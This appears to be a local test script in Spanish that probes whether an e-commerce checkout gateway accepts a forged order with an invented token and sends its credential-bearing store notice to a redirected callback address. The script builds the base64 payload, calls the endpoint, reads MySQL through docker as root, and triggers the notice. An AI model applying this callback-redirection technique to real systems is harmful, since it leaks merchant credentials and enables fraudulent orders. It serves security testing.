#!/bin/sh
# 2026-12-19 · tarea 159. Sólo LOCAL. ¿La puerta de Corbeta acepta un pedido con token inventado y la dirección del aviso
# cambiada, y el aviso (con su credencial) le llega a esa dirección?
# 1) en otra consola: node tablero/tasks/ecommerce/artifacts/probe-notice-receiver.mjs 5299 /tmp/received.jsonl
#    (anota qué llega; de la credencial sólo guarda el usuario)
# 2) sh tablero/tasks/ecommerce/artifacts/probe-corbeta-notice.sh <hash de una sucursal de Corbeta en local>
set -e
HASH=${1:?hash de la sucursal de Corbeta en local}
KEY="probe_corb_$(date +%s)"
Q=$(node -e '
const b=s=>Buffer.from(s).toString("base64");
const key=process.argv[1];
const order={id:key,order_key:key,total:"1500000",currency:"COP",billing:{first_name:"PRUEBA",last_name:"AVISO",phone:"300"+String(Date.now()).slice(-7),email:key+"@example.com",document_type:"CC",document_number:"10"+String(Date.now()).slice(-8)}};
const q=new URLSearchParams({o:b(JSON.stringify(order)),p:b(JSON.stringify([{product_id:1,name:"Televisor de prueba",price:"1500000",quantity:1}])),t:b("token-inventado"),u:b("https://tienda.test/return"),ps:b("http://host.docker.internal:5299/aviso-desviado")});
console.log(q.toString());' "$KEY")
curl -s -o /dev/null -w 'checkout: http=%{http_code} redirect=%{redirect_url}\n' "http://localhost/api/onboarding/checkout/$HASH?$Q"
UREQ=$(docker exec legacy-backend-mysql-1 sh -c "mysql -uroot -p\"\$MYSQL_ROOT_PASSWORD\" -N creditop -e \"SELECT user_request_id FROM ecommerce_requests WHERE order_key='$KEY'\"" 2>/dev/null)
docker exec legacy-backend-mysql-1 sh -c "mysql -uroot -p\"\$MYSQL_ROOT_PASSWORD\" creditop -e \"SELECT id, ecommerce_id, user_request_id, process_url FROM ecommerce_requests WHERE order_key='$KEY'\"" 2>/dev/null
make -s harness-recipe CODE="app(\\Modules\\Onboarding\\App\\Services\\EcommerceRequestService::class)->notifyStoreForUserRequest($UREQ); return true;" | tail -2
echo "mirá el archivo del receptor"
